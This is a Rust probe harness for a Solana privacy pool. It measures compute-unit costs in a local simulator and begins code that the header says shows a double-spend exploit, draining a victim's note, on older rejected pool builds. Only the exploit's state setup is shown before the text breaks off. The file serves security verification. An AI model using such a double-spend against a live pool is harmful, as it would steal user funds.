//! Worst-case lifecycle CU probes and unfixed-ELF / V2-PIN-1 exploit verification for Aspis V2-PIN-2.
//!
//! Modes:
//! 1. `v2_pin2_probes worst <repaired_pool.so> <verifier.so> <spl_noop.so> <out.json>`
//!    Runs all 9 referee worst-case lifecycle CU probes across `AS2I`, `AS2D`, and `AS2C`
//!    plus the 512-byte encrypted-note payload rollover prefunded `AS2D` probe.
//! 2. `v2_pin2_probes unfixed <rejected_pin2_pool.so> <v2_pin1_pool.so> <verifier.so> <spl_noop.so> <bad_ret_verifier.so> <out.json> [proof_cache_dir]`
//!    Proves:
//!      - F1 exploit succeeds on rejected V2-PIN-2 ELF (`b3a7ba3e...`): 3 spends of 1 note drain victim.
//!      - F1 exploit ALSO succeeds on V2-PIN-1 Pool ELF (`a0f5175f...`): 3 spends of 1 note drain victim.
//!      - F2 negative tests (BPFLoader2 policy mismatch & unsupported loader) FAIL to reject before
//!        verifier invocation on rejected V2-PIN-2 ELF (`b3a7ba3e...`).
//!      - F4 negative test (zero-fee transfer with non-zero vault bump hints `[0xAA, 0xBB]`) is
//!        wrongly ACCEPTED on rejected V2-PIN-2 ELF (`b3a7ba3e...`).

use anyhow::{anyhow, ensure, Result};
use aspis_core::digest::LegacyHashFn;
use aspis_core::field::{M31, P};
use aspis_pool::pair_forest_w24::{
    encode_pair_forest_checkpoint_w24_instruction, encode_pair_forest_deposit_w24_instruction,
    encode_pair_forest_deposit_w24_instruction_with_payload,
    encode_pair_forest_initialize_w24_instruction,
};
use aspis_pool::*;
use aspis_prover::HOST_HASH;
use aspis_r1_cost_probe::{f5w24_one_tx, f5w24_prover, transport::Variant};
use aspis_statement::pool_v1::f5w24_trace::{build_transfer_trace_24, build_withdrawal_trace_24};
use aspis_statement::pool_v1::f5w24_types::{
    pair_forest_output_lane_24, IncrementalMerkleTree24, OutputNoteWitness24,
    PairForestCheckpoint24, PairForestLaneState24, PairForestTerminalRequest24,
    PairInputNoteWitness24, PairLeafWitness24, PairLiveSnapshot24,
    PrivateTransferPublic24, WithdrawalPublic24, PAIR_CAPACITY_24, ROOT_PAGE_24_ACCOUNT_BYTES,
    ROOT_PAGE_24_CAPACITY_LOG2, ROOT_PAGE_24_DIGEST_VER, ROOT_PAGE_24_HEADER_BYTES,
    ROOT_PAGE_24_MAGIC, ROOT_PAGE_24_VERSION,
};
use aspis_statement::pool_v1::*;
use aspis_statement::poseidon24::{
    derive_nullifier_24, derive_owner_key_24, encode_digest24_canonical, merkle_node_compress_24,
    note_commitment_24, pair_forest_global_root_24, Digest24, PAIR_EMPTY_ROOTS_24,
};
use aspis_statement::VALUE_LIMIT;
use litesvm::LiteSVM;
use sha2::{Digest as _, Sha256};
use solana_account::Account;
use solana_address::Address;
use solana_instruction::{account_meta::AccountMeta, Instruction};
use solana_keypair::Keypair;
use solana_message::{v1, VersionedMessage};
use solana_program::pubkey::Pubkey;
use solana_signer::Signer;
use solana_transaction::versioned::VersionedTransaction;
use std::fs;
use std::path::Path;

const POOL: Pubkey = Pubkey::new_from_array([0x41; 32]);
const MINT: Pubkey = Pubkey::new_from_array([0x42; 32]);
const REGISTRY: Pubkey = Pubkey::new_from_array([0x44; 32]);
const VERIFIER: Pubkey = Pubkey::new_from_array([0x46; 32]);
const VCHECK: Pubkey = Pubkey::new_from_array([0x47; 32]);
const PROOF_KEY: Pubkey = Pubkey::new_from_array([0x48; 32]);
const SRC_TOKEN: Pubkey = Pubkey::new_from_array([0x51; 32]);
const PAYOUT: Pubkey = Pubkey::new_from_array([9; 32]);
const DEST: Pubkey = Pubkey::new_from_array([6; 32]);
const DOMAIN: [u8; 32] = [0x55; 32];
const POLICY: [u8; 32] = [7; 32];
const SYSTEM: Pubkey = Pubkey::new_from_array([0; 32]);
const STRICT_LIMIT: u32 = 1_299_999;

const PROFILE: [u8; 32] = [
    0x7e, 0xb0, 0xf1, 0x0d, 0x80, 0xaf, 0xab, 0x5b, 0xac, 0x95, 0x68, 0x00, 0xb9, 0x38, 0x83, 0x10,
    0xd1, 0x38, 0xce, 0x5e, 0xc0, 0x2c, 0x0d, 0xf8, 0xe2, 0x08, 0xee, 0xb7, 0x5e, 0xc5, 0x86, 0x6e,
];
const RELEASE: [u8; 32] = [
    0xab, 0xec, 0x85, 0x1c, 0xce, 0x3f, 0xc5, 0xe1, 0x57, 0x4e, 0xda, 0xf2, 0xe7, 0x24, 0x82, 0x13,
    0xcc, 0x45, 0x3d, 0x30, 0x59, 0x20, 0x17, 0x23, 0x4e, 0x7d, 0x5c, 0xcb, 0x4e, 0x87, 0xf2, 0x19,
];

fn addr(p: Pubkey) -> Address {
    Address::new_from_array(p.to_bytes())
}

fn sha_hex(b: &[u8]) -> String {
    let d: [u8; 32] = Sha256::digest(b).into();
    d.iter().map(|x| format!("{x:02x}")).collect()
}

fn sha_slices(slices: &[&[u8]]) -> [u8; 32] {
    let mut h = Sha256::new();
    for s in slices {
        h.update(s);
    }
    h.finalize().into()
}

fn meta(k: Pubkey, s: bool, w: bool) -> AccountMeta {
    if w {
        AccountMeta::new(addr(k), s)
    } else {
        AccountMeta::new_readonly(addr(k), s)
    }
}

fn mint_data(decimals: u8) -> Vec<u8> {
    let mut d = vec![0u8; 82];
    d[36..44].copy_from_slice(&u64::MAX.to_le_bytes());
    d[44] = decimals;
    d[45] = 1;
    d
}

fn token_acct_data(mint: Pubkey, auth: Pubkey, amount: u64) -> Vec<u8> {
    let mut d = vec![0u8; 165];
    d[..32].copy_from_slice(mint.as_ref());
    d[32..64].copy_from_slice(auth.as_ref());
    d[64..72].copy_from_slice(&amount.to_le_bytes());
    d[108] = 1;
    d
}

fn build_root_page_24(
    lane_key: Pubkey,
    page_number: u64,
    first_seq: u64,
    roots: &[Digest24],
) -> Vec<u8> {
    let mut p = vec![0u8; ROOT_PAGE_24_ACCOUNT_BYTES];
    p[..4].copy_from_slice(&ROOT_PAGE_24_MAGIC);
    p[4] = ROOT_PAGE_24_VERSION;
    p[5] = ROOT_PAGE_24_CAPACITY_LOG2;
    p[6] = ROOT_PAGE_24_DIGEST_VER;
    p[8..40].copy_from_slice(lane_key.as_ref());
    p[40..48].copy_from_slice(&page_number.to_le_bytes());
    p[48..56].copy_from_slice(&first_seq.to_le_bytes());
    p[56..58].copy_from_slice(&(roots.len() as u16).to_le_bytes());
    for (i, r) in roots.iter().enumerate() {
        let s = ROOT_PAGE_24_HEADER_BYTES + i * 40;
        p[s..s + 40].copy_from_slice(&encode_digest24_canonical(r));
    }
    p
}

fn make_carrier_payload(withdrawal: bool) -> (Vec<u8>, [u8; 32]) {
    let mut data = vec![0x33u8; 400];
    data[..4].copy_from_slice(&POOL_V1_DELIVERY_CARRIER_MAGIC);
    data[4] = POOL_V2_DELIVERY_CARRIER_VERSION;
    data[POOL_V1_DELIVERY_CARRIER_KIND_OFFSET] = if withdrawal { 2 } else { 1 };
    data[POOL_V2_DELIVERY_CARRIER_SCHEME_OFFSET] = 1;
    let digest = sha_slices(&[
        POOL_V1_DELIVERY_DIGEST_DOMAIN,
        &data[POOL_V2_DELIVERY_RANGE_START..],
    ]);
    (data, digest)
}

fn digest(seed: u32) -> Digest24 {
    core::array::from_fn(|i| M31(((seed.wrapping_mul(17).wrapping_add(i as u32 + 3)) % (P - 1)) + 1))
}

fn compute_lane_merkle_siblings(
    leaves: &[Digest24],
    leaf_index: usize,
    expected_root: Digest24,
) -> Result<[Digest24; 20]> {
    let mut sibs = [PAIR_EMPTY_ROOTS_24[0]; 20];
    let mut cur: Vec<Digest24> = leaves.to_vec();
    let mut idx = leaf_index;
    for level in 0..20 {
        let sib_idx = idx ^ 1;
        sibs[level] = if sib_idx < cur.len() {
            cur[sib_idx]
        } else {
            PAIR_EMPTY_ROOTS_24[level]
        };
        let parent_count = (cur.len() + 1) / 2;
        let mut next = Vec::with_capacity(parent_count);
        for p in 0..parent_count {
            let left = cur[2 * p];
            let right = if 2 * p + 1 < cur.len() {
                cur[2 * p + 1]
            } else {
                PAIR_EMPTY_ROOTS_24[level]
            };
            next.push(merkle_node_compress_24(&left, &right));
        }
        cur = next;
        idx >>= 1;
    }
    ensure!(cur.len() == 1 && cur[0] == expected_root, "lane root mismatch");
    Ok(sibs)
}

fn compute_super_root_siblings(lane_roots: &[Digest24; 8], lane: usize) -> [Digest24; 3] {
    let s0 = lane_roots[lane ^ 1];
    let l1: [Digest24; 4] =
        core::array::from_fn(|i| merkle_node_compress_24(&lane_roots[2 * i], &lane_roots[2 * i + 1]));
    let s1 = l1[(lane >> 1) ^ 1];
    let l2: [Digest24; 2] =
        core::array::from_fn(|i| merkle_node_compress_24(&l1[2 * i], &l1[2 * i + 1]));
    let s2 = l2[(lane >> 2) ^ 1];
    [s0, s1, s2]
}

fn send_signed_tx(
    s: &mut LiteSVM,
    ixs: &[Instruction],
    signers: &[&Keypair],
    cu_limit: u32,
) -> Result<u64, String> {
    s.expire_blockhash();
    let config = v1::TransactionConfig::empty()
        .with_priority_fee(0)
        .with_compute_unit_limit(cu_limit)
        .with_loaded_accounts_data_size_limit(8 * 1024 * 1024)
        .with_heap_size(256 * 1024);
    let msg = VersionedMessage::V1(
        v1::Message::try_compile_with_config(&signers[0].pubkey(), ixs, s.latest_blockhash(), config)
            .map_err(|e| format!("{e:?}"))?,
    );
    let tx = VersionedTransaction::try_new(msg, signers).map_err(|e| format!("{e:?}"))?;
    s.send_transaction(tx)
        .map(|r| r.compute_units_consumed)
        .map_err(|e| format!("{e:?}"))
}

fn make_svm(pool_elf: &[u8], verifier_elf: &[u8], noop_elf: &[u8], payer: &Keypair) -> Result<LiteSVM> {
    let mut s = LiteSVM::new().with_sigverify(true);
    let mut cb = solana_compute_budget::compute_budget::ComputeBudget::new_with_defaults(false);
    cb.compute_unit_limit = STRICT_LIMIT as u64;
    cb.heap_size = 256 * 1024;
    s = s.with_compute_budget(cb);
    s.warp_to_slot(150);
    s.add_program(addr(Pubkey::new_from_array(POOL_V1_DELIVERY_CARRIER_PROGRAM)), noop_elf)
        .map_err(|e| anyhow!("{e:?}"))?;
    s.add_program(addr(POOL), pool_elf)
        .map_err(|e| anyhow!("{e:?}"))?;
    s.add_program(addr(VERIFIER), verifier_elf)
        .map_err(|e| anyhow!("{e:?}"))?;
    s.set_account(
        payer.pubkey(),
        Account {
            lamports: 10_000_000_000_000_000,
            data: vec![],
            owner: addr(SYSTEM),
            executable: false,
            rent_epoch: 0,
        },
    )
    .map_err(|e| anyhow!("{e:?}"))?;
    Ok(s)
}

fn init_ix(native: bool, payer: Pubkey) -> (Instruction, Pubkey, [Pubkey; 8], Pubkey) {
    let asset_mint = if native { NATIVE_SOL_ASSET_MINT } else { MINT };
    let token_prog = if native {
        NATIVE_SOL_TOKEN_PROGRAM_ID
    } else {
        LEGACY_SPL_TOKEN_PROGRAM_ID
    };
    let asset_id = if native { M31(1) } else { M31(77) };
    let (master, _) = pool_v1_pair_forest_master_address(&POOL, &asset_mint);
    let lanes: [Pubkey; 8] = core::array::from_fn(|i| {
        pool_v1_pair_forest_lane_address(&POOL, &master, i as u8).unwrap().0
    });
    let vault = if native {
        pool_v1_native_vault_address(&POOL, &master).0
    } else {
        pool_v1_vault_token_account_address(&POOL, &master).0
    };
    let init = PoolInitializationV1 {
        asset_mint: asset_mint.to_bytes(),
        token_program: token_prog.to_bytes(),
        deployment_domain: DOMAIN,
        asset_id,
        verifier_policy: VerifierPolicyV1 {
            registry_program: REGISTRY.to_bytes(),
            registry_authority: [0; 32],
            policy_binding: POLICY,
            flags: POOL_V1_VERIFIER_POLICY_FLAG_IMMUTABLE_REGISTRY
                | POOL_V1_VERIFIER_POLICY_FLAG_IMMUTABLE_DEPLOYMENT,
        },
    };
    let data = encode_pair_forest_initialize_w24_instruction(&init).unwrap().to_vec();
    let mut accounts = vec![meta(master, false, true)];
    for l in lanes {
        accounts.push(meta(l, false, true));
    }
    if native {
        accounts.push(meta(vault, false, true));
    } else {
        accounts.push(meta(MINT, false, false));
        accounts.push(meta(vault, false, true));
        accounts.push(meta(LEGACY_SPL_TOKEN_PROGRAM_ID, false, false));
    }
    accounts.push(meta(payer, true, true));
    accounts.push(meta(SYSTEM, false, false));
    (
        Instruction {
            program_id: addr(POOL),
            accounts,
            data,
        },
        master,
        lanes,
        vault,
    )
}

fn run_worst_lifecycle_cu(
    pool_elf: &[u8],
    verifier_elf: &[u8],
    noop_elf: &[u8],
) -> Result<serde_json::Value> {
    let payer = Keypair::new();
    let payer_pk = Pubkey::new_from_array(payer.pubkey().to_bytes());
    let dep_auth = Keypair::new();
    let dep_auth_pk = Pubkey::new_from_array(dep_auth.pubkey().to_bytes());
    let mut rows = Vec::new();

    // 1. AS2I SPL all 10 PDAs prefunded, decimals=13
    {
        let mut s = make_svm(pool_elf, verifier_elf, noop_elf, &payer)?;
        let (spl_init, spl_master, spl_lanes, spl_vault) = init_ix(false, payer_pk);
        s.set_account(addr(MINT), Account { lamports: 10_000_000, data: mint_data(13), owner: addr(LEGACY_SPL_TOKEN_PROGRAM_ID), executable: false, rent_epoch: 0 }).unwrap();
        for pk in [spl_master, spl_vault].into_iter().chain(spl_lanes) {
            s.set_account(addr(pk), Account { lamports: 1, data: vec![], owner: addr(SYSTEM), executable: false, rent_epoch: 0 }).unwrap();
        }
        let cu = send_signed_tx(&mut s, &[spl_init], &[&payer], STRICT_LIMIT).map_err(|e| anyhow!("{e}"))?;
        println!("  as2i_spl_all_10_pdas_prefunded: CU={cu}");
        rows.push(serde_json::json!({"case": "as2i_spl_all_10_pdas_prefunded", "cu": cu, "under_1300000": cu < 1_300_000}));
    }

    // 2. AS2I SOL all 10 PDAs prefunded
    {
        let mut s = make_svm(pool_elf, verifier_elf, noop_elf, &payer)?;
        let (sol_init, sol_master, sol_lanes, sol_vault) = init_ix(true, payer_pk);
        for pk in [sol_master, sol_vault].into_iter().chain(sol_lanes) {
            s.set_account(addr(pk), Account { lamports: 1, data: vec![], owner: addr(SYSTEM), executable: false, rent_epoch: 0 }).unwrap();
        }
        let cu = send_signed_tx(&mut s, &[sol_init], &[&payer], STRICT_LIMIT).map_err(|e| anyhow!("{e}"))?;
        println!("  as2i_sol_all_10_pdas_prefunded: CU={cu}");
        rows.push(serde_json::json!({"case": "as2i_sol_all_10_pdas_prefunded", "cu": cu, "under_1300000": cu < 1_300_000}));
    }

    let max_amt = VALUE_LIMIT - 1;
    let owner_k = digest(701);
    let salt_k = digest(702);

    // 3. AS2D SPL genesis d=13 max_amt prefunded page 0
    {
        let mut s = make_svm(pool_elf, verifier_elf, noop_elf, &payer)?;
        let (spl_init, spl_master, spl_lanes, spl_vault) = init_ix(false, payer_pk);
        s.set_account(addr(MINT), Account { lamports: 10_000_000, data: mint_data(13), owner: addr(LEGACY_SPL_TOKEN_PROGRAM_ID), executable: false, rent_epoch: 0 }).unwrap();
        send_signed_tx(&mut s, &[spl_init], &[&payer], STRICT_LIMIT).map_err(|e| anyhow!("{e}"))?;
        s.set_account(addr(SRC_TOKEN), Account { lamports: 10_000_000, data: token_acct_data(MINT, dep_auth_pk, u64::MAX), owner: addr(LEGACY_SPL_TOKEN_PROGRAM_ID), executable: false, rent_epoch: 0 }).unwrap();
        let cm = note_commitment_24(&owner_k, max_amt, M31(77), &salt_k);
        let lid = pair_forest_output_lane_24(&cm).unwrap();
        let lpk = spl_lanes[usize::from(lid)];
        let p0 = pool_v1_root_page_address(&POOL, &lpk, 0).0;
        s.set_account(addr(p0), Account { lamports: 1, data: vec![], owner: addr(SYSTEM), executable: false, rent_epoch: 0 }).unwrap();
        let ix = Instruction {
            program_id: addr(POOL),
            accounts: vec![
                meta(spl_master, false, false),
                meta(lpk, false, true),
                meta(p0, false, true),
                meta(MINT, false, false),
                meta(SRC_TOKEN, false, true),
                meta(dep_auth_pk, true, false),
                meta(spl_vault, false, true),
                meta(LEGACY_SPL_TOKEN_PROGRAM_ID, false, false),
                meta(payer_pk, true, true),
                meta(SYSTEM, false, false),
            ],
            data: encode_pair_forest_deposit_w24_instruction(&owner_k, &salt_k, max_amt)?.to_vec(),
        };
        let cu = send_signed_tx(&mut s, &[ix], &[&payer, &dep_auth], STRICT_LIMIT).map_err(|e| anyhow!("{e}"))?;
        println!("  as2d_spl_genesis_d13_max_amt_prefunded_page0: CU={cu}");
        rows.push(serde_json::json!({"case": "as2d_spl_genesis_d13_max_amt_prefunded_page0", "cu": cu, "under_1300000": cu < 1_300_000}));
    }

    // Helper for SPL rollover 127->128
    let mut tree127 = IncrementalMerkleTree24::empty();
    let mut roots127 = vec![tree127.root];
    for i in 0..127u32 {
        let leaf = PairLeafWitness24::single_output(digest(800 + i)).unwrap().leaf_digest();
        tree127 = tree127.append_one(leaf).unwrap().0;
        roots127.push(tree127.root);
    }

    // 4, 5, 10: AS2D SPL rollover 127->128 (fresh, prefunded, prefunded + 512B encrypted payload)
    for (case_name, prefund, payload_len) in [
        ("as2d_spl_rollover_127_fresh", false, 0usize),
        ("as2d_spl_rollover_127_prefunded", true, 0usize),
        ("as2d_spl_rollover_127_prefunded_512b_payload", true, POOL_V1_ENCRYPTED_NOTE_PAYLOAD_MAX_BYTES),
    ] {
        let mut s = make_svm(pool_elf, verifier_elf, noop_elf, &payer)?;
        let (spl_init, spl_master, spl_lanes, spl_vault) = init_ix(false, payer_pk);
        s.set_account(addr(MINT), Account { lamports: 10_000_000, data: mint_data(13), owner: addr(LEGACY_SPL_TOKEN_PROGRAM_ID), executable: false, rent_epoch: 0 }).unwrap();
        send_signed_tx(&mut s, &[spl_init], &[&payer], STRICT_LIMIT).map_err(|e| anyhow!("{e}"))?;
        s.set_account(addr(SRC_TOKEN), Account { lamports: 10_000_000, data: token_acct_data(MINT, dep_auth_pk, u64::MAX), owner: addr(LEGACY_SPL_TOKEN_PROGRAM_ID), executable: false, rent_epoch: 0 }).unwrap();
        let cm = note_commitment_24(&owner_k, max_amt, M31(77), &salt_k);
        let lid = pair_forest_output_lane_24(&cm).unwrap();
        let lpk = spl_lanes[usize::from(lid)];
        let lb = pool_v1_pair_forest_lane_address(&POOL, &spl_master, lid).unwrap().1;
        let p0 = pool_v1_root_page_address(&POOL, &lpk, 0).0;
        let p1 = pool_v1_root_page_address(&POOL, &lpk, 1).0;
        let ls = PairForestLaneState24 { master: spl_master.to_bytes(), lane_id: lid, bump: lb, tree: tree127 };
        s.set_account(addr(lpk), Account { lamports: 100_000_000, data: ls.encode().to_vec(), owner: addr(POOL), executable: false, rent_epoch: 0 }).unwrap();
        s.set_account(addr(p0), Account { lamports: 100_000_000, data: build_root_page_24(lpk, 0, 0, &roots127), owner: addr(POOL), executable: false, rent_epoch: 0 }).unwrap();
        if prefund {
            s.set_account(addr(p1), Account { lamports: 1, data: vec![], owner: addr(SYSTEM), executable: false, rent_epoch: 0 }).unwrap();
        }
        let payload = vec![0xD5u8; payload_len];
        let data = encode_pair_forest_deposit_w24_instruction_with_payload(&owner_k, &salt_k, max_amt, &payload)?;
        let ix = Instruction {
            program_id: addr(POOL),
            accounts: vec![
                meta(spl_master, false, false),
                meta(lpk, false, true),
                meta(p0, false, false),
                meta(p1, false, true),
                meta(MINT, false, false),
                meta(SRC_TOKEN, false, true),
                meta(dep_auth_pk, true, false),
                meta(spl_vault, false, true),
                meta(LEGACY_SPL_TOKEN_PROGRAM_ID, false, false),
                meta(payer_pk, true, true),
                meta(SYSTEM, false, false),
            ],
            data,
        };
        let cu = send_signed_tx(&mut s, &[ix], &[&payer, &dep_auth], STRICT_LIMIT).map_err(|e| anyhow!("{e}"))?;
        println!("  {case_name}: CU={cu}");
        rows.push(serde_json::json!({"case": case_name, "cu": cu, "under_1300000": cu < 1_300_000}));
    }

    // 6, 7: AS2D SPL tree boundary last leaf (2^20 - 1 -> 2^20), fresh & prefunded
    let boundary_tree = IncrementalMerkleTree24 {
        next_leaf_index: PAIR_CAPACITY_24 - 1,
        root: digest(901),
        frontier: core::array::from_fn(|l| digest(910 + l as u32)),
    };
    let mut roots_p8191 = vec![digest(950); 128];
    roots_p8191[127] = boundary_tree.root;

    for (case_name, prefund) in [
        ("as2d_spl_tree_boundary_last_leaf_fresh", false),
        ("as2d_spl_tree_boundary_last_leaf_prefunded", true),
    ] {
        let mut s = make_svm(pool_elf, verifier_elf, noop_elf, &payer)?;
        let (spl_init, spl_master, spl_lanes, spl_vault) = init_ix(false, payer_pk);
        s.set_account(addr(MINT), Account { lamports: 10_000_000, data: mint_data(13), owner: addr(LEGACY_SPL_TOKEN_PROGRAM_ID), executable: false, rent_epoch: 0 }).unwrap();
        send_signed_tx(&mut s, &[spl_init], &[&payer], STRICT_LIMIT).map_err(|e| anyhow!("{e}"))?;
        s.set_account(addr(SRC_TOKEN), Account { lamports: 10_000_000, data: token_acct_data(MINT, dep_auth_pk, u64::MAX), owner: addr(LEGACY_SPL_TOKEN_PROGRAM_ID), executable: false, rent_epoch: 0 }).unwrap();
        let cm = note_commitment_24(&owner_k, max_amt, M31(77), &salt_k);
        let lid = pair_forest_output_lane_24(&cm).unwrap();
        let lpk = spl_lanes[usize::from(lid)];
        let lb = pool_v1_pair_forest_lane_address(&POOL, &spl_master, lid).unwrap().1;
        let p8191 = pool_v1_root_page_address(&POOL, &lpk, 8191).0;
        let p8192 = pool_v1_root_page_address(&POOL, &lpk, 8192).0;
        let ls = PairForestLaneState24 { master: spl_master.to_bytes(), lane_id: lid, bump: lb, tree: boundary_tree };
        s.set_account(addr(lpk), Account { lamports: 100_000_000, data: ls.encode().to_vec(), owner: addr(POOL), executable: false, rent_epoch: 0 }).unwrap();
        s.set_account(addr(p8191), Account { lamports: 100_000_000, data: build_root_page_24(lpk, 8191, 8191 * 128, &roots_p8191), owner: addr(POOL), executable: false, rent_epoch: 0 }).unwrap();
        if prefund {
            s.set_account(addr(p8192), Account { lamports: 1, data: vec![], owner: addr(SYSTEM), executable: false, rent_epoch: 0 }).unwrap();
        }
        let ix = Instruction {
            program_id: addr(POOL),
            accounts: vec![
                meta(spl_master, false, false),
                meta(lpk, false, true),
                meta(p8191, false, false),
                meta(p8192, false, true),
                meta(MINT, false, false),
                meta(SRC_TOKEN, false, true),
                meta(dep_auth_pk, true, false),
                meta(spl_vault, false, true),
                meta(LEGACY_SPL_TOKEN_PROGRAM_ID, false, false),
                meta(payer_pk, true, true),
                meta(SYSTEM, false, false),
            ],
            data: encode_pair_forest_deposit_w24_instruction(&owner_k, &salt_k, max_amt)?.to_vec(),
        };
        let cu = send_signed_tx(&mut s, &[ix], &[&payer, &dep_auth], STRICT_LIMIT).map_err(|e| anyhow!("{e}"))?;
        println!("  {case_name}: CU={cu}");
        rows.push(serde_json::json!({"case": case_name, "cu": cu, "under_1300000": cu < 1_300_000}));
    }

    // 8. AS2D SOL tree boundary last leaf prefunded
    {
        let mut s = make_svm(pool_elf, verifier_elf, noop_elf, &payer)?;
        let (sol_init, sol_master, sol_lanes, sol_vault) = init_ix(true, payer_pk);
        send_signed_tx(&mut s, &[sol_init], &[&payer], STRICT_LIMIT).map_err(|e| anyhow!("{e}"))?;
        let cm = note_commitment_24(&owner_k, max_amt, M31(1), &salt_k);
        let lid = pair_forest_output_lane_24(&cm).unwrap();
        let lpk = sol_lanes[usize::from(lid)];
        let lb = pool_v1_pair_forest_lane_address(&POOL, &sol_master, lid).unwrap().1;
        let p8191 = pool_v1_root_page_address(&POOL, &lpk, 8191).0;
        let p8192 = pool_v1_root_page_address(&POOL, &lpk, 8192).0;
        let ls = PairForestLaneState24 { master: sol_master.to_bytes(), lane_id: lid, bump: lb, tree: boundary_tree };
        s.set_account(addr(lpk), Account { lamports: 100_000_000, data: ls.encode().to_vec(), owner: addr(POOL), executable: false, rent_epoch: 0 }).unwrap();
        s.set_account(addr(p8191), Account { lamports: 100_000_000, data: build_root_page_24(lpk, 8191, 8191 * 128, &roots_p8191), owner: addr(POOL), executable: false, rent_epoch: 0 }).unwrap();
        s.set_account(addr(p8192), Account { lamports: 1, data: vec![], owner: addr(SYSTEM), executable: false, rent_epoch: 0 }).unwrap();
        let ix = Instruction {
            program_id: addr(POOL),
            accounts: vec![
                meta(sol_master, false, false),
                meta(lpk, false, true),
                meta(p8191, false, false),
                meta(p8192, false, true),
                meta(payer_pk, true, true),
                meta(sol_vault, false, true),
                meta(SYSTEM, false, false),
            ],
            data: encode_pair_forest_deposit_w24_instruction(&owner_k, &salt_k, max_amt)?.to_vec(),
        };
        let cu = send_signed_tx(&mut s, &[ix], &[&payer], STRICT_LIMIT).map_err(|e| anyhow!("{e}"))?;
        println!("  as2d_sol_tree_boundary_last_leaf_prefunded: CU={cu}");
        rows.push(serde_json::json!({"case": "as2d_sol_tree_boundary_last_leaf_prefunded", "cu": cu, "under_1300000": cu < 1_300_000}));
    }

    // 9. AS2C prefunded max lanes (2^20) + max seq (u64::MAX - 1)
    {
        let mut s = make_svm(pool_elf, verifier_elf, noop_elf, &payer)?;
        let (sol_init, sol_master, sol_lanes, _) = init_ix(true, payer_pk);
        send_signed_tx(&mut s, &[sol_init], &[&payer], STRICT_LIMIT).map_err(|e| anyhow!("{e}"))?;
        let mut m = decode_pool_v1_pair_forest_master_v1(&s.get_account(&addr(sol_master)).unwrap().data).unwrap();
        m.has_checkpoint = true;
        m.next_checkpoint_sequence = u64::MAX - 1;
        m.last_checkpoint_lane_sequences = [PAIR_CAPACITY_24 - 1; 8];
        let mut ma = s.get_account(&addr(sol_master)).unwrap();
        ma.data = encode_pool_v1_pair_forest_master_v1(&m).unwrap().to_vec();
        s.set_account(addr(sol_master), ma).unwrap();
        let full_tree = IncrementalMerkleTree24 {
            next_leaf_index: PAIR_CAPACITY_24,
            root: digest(999),
            frontier: core::array::from_fn(|l| PAIR_EMPTY_ROOTS_24[l]),
        };
        for i in 0..8usize {
            let lb = pool_v1_pair_forest_lane_address(&POOL, &sol_master, i as u8).unwrap().1;
            let ls = PairForestLaneState24 { master: sol_master.to_bytes(), lane_id: i as u8, bump: lb, tree: full_tree };
            let mut la = s.get_account(&addr(sol_lanes[i])).unwrap();
            la.data = ls.encode().to_vec();
            s.set_account(addr(sol_lanes[i]), la).unwrap();
        }
        let ckpt_max = pool_v1_pair_forest_checkpoint_address(&POOL, &sol_master, u64::MAX - 1).0;
        s.set_account(addr(ckpt_max), Account { lamports: 1, data: vec![], owner: addr(SYSTEM), executable: false, rent_epoch: 0 }).unwrap();
        let mut accs = vec![meta(sol_master, false, true)];
        for l in sol_lanes {
            accs.push(meta(l, false, false));
        }
        accs.extend([meta(ckpt_max, false, true), meta(payer_pk, true, true), meta(SYSTEM, false, false)]);
        let cu = send_signed_tx(
            &mut s,
            &[Instruction { program_id: addr(POOL), accounts: accs, data: encode_pair_forest_checkpoint_w24_instruction().to_vec() }],
            &[&payer],
            STRICT_LIMIT,
        ).map_err(|e| anyhow!("{e}"))?;
        println!("  as2c_prefunded_max_lanes_max_seq: CU={cu}");
        rows.push(serde_json::json!({"case": "as2c_prefunded_max_lanes_max_seq", "cu": cu, "under_1300000": cu < 1_300_000}));
    }

    Ok(serde_json::json!(rows))
}

/// Demonstrate the F1 non-canonical `marker_bump` double/triple-spend exploit (plus F4 zero-fee
/// non-zero vault hint bug) against ANY old 5-byte-hint Pool ELF (both V2-PIN-1 `a0f5175f...`
/// and rejected V2-PIN-2 `b3a7ba3e...`).
/// Because V2-PIN-1 has only `ASQ2` (no `AS2I`/`AS2D`/`AS2C`), pool state is seeded identically
/// to a genesis SOL pool with an attacker 1,000-unit note and a victim 1,000-unit note (2,000 units
/// = 2,000,000,000 lamports in vault + rent minimum).
fn run_old_elf_f1_f2_f4_exploit(
    label: &str,
    old_pool_elf: &[u8],
    verifier_elf: &[u8],
    noop_elf: &[u8],
    bad_ret_elf: &[u8],
    cache_dir: Option<&Path>,
) -> Result<serde_json::Value> {
    let payer = Keypair::new();
    let payer_pk = Pubkey::new_from_array(payer.pubkey().to_bytes());
    let mut s = make_svm(old_pool_elf, verifier_elf, noop_elf, &payer)?;

    let (master_key, master_bump) = pool_v1_pair_forest_master_address(&POOL, &NATIVE_SOL_ASSET_MINT);
    let lanes: [(Pubkey, u8); 8] = core::array::from_fn(|i| {
        pool_v1_pair_forest_lane_address(&POOL, &master_key, i as u8).unwrap()
    });
    let (vault_key, vault_bump) = pool_v1_native_vault_address(&POOL, &master_key);
    let (ckpt0_key, ckpt0_bump) = pool_v1_pair_forest_checkpoint_address(&POOL, &master_key, 0);

    // Build 8 lanes with attacker's 1,000-unit note + victim's 1,000-unit note
    let atk_nk = digest(100);
    let atk_ok = derive_owner_key_24(&atk_nk);
    let atk_salt = digest(101);
    let atk_cm = note_commitment_24(&atk_ok, 1_000, M31(1), &atk_salt);
    let atk_lane = pair_forest_output_lane_24(&atk_cm).unwrap();
    let atk_pl = PairLeafWitness24::single_output(atk_cm).unwrap();

    let vic_cm = note_commitment_24(&derive_owner_key_24(&digest(200)), 1_000, M31(1), &digest(201));
    let vic_lane = pair_forest_output_lane_24(&vic_cm).unwrap();
    let vic_pl = PairLeafWitness24::single_output(vic_cm).unwrap();

    let mut trees: [IncrementalMerkleTree24; 8] = [IncrementalMerkleTree24::empty(); 8];
    let mut lane_leaves: [Vec<Digest24>; 8] = Default::default();
    let mut lane_roots_hist: [Vec<Digest24>; 8] = core::array::from_fn(|i| vec![trees[i].root]);

    let atk_idx = lane_leaves[usize::from(atk_lane)].len() as u64;
    trees[usize::from(atk_lane)] = trees[usize::from(atk_lane)].append_one(atk_pl.leaf_digest()).unwrap().0;
    lane_leaves[usize::from(atk_lane)].push(atk_pl.leaf_digest());
    lane_roots_hist[usize::from(atk_lane)].push(trees[usize::from(atk_lane)].root);

    trees[usize::from(vic_lane)] = trees[usize::from(vic_lane)].append_one(vic_pl.leaf_digest()).unwrap().0;
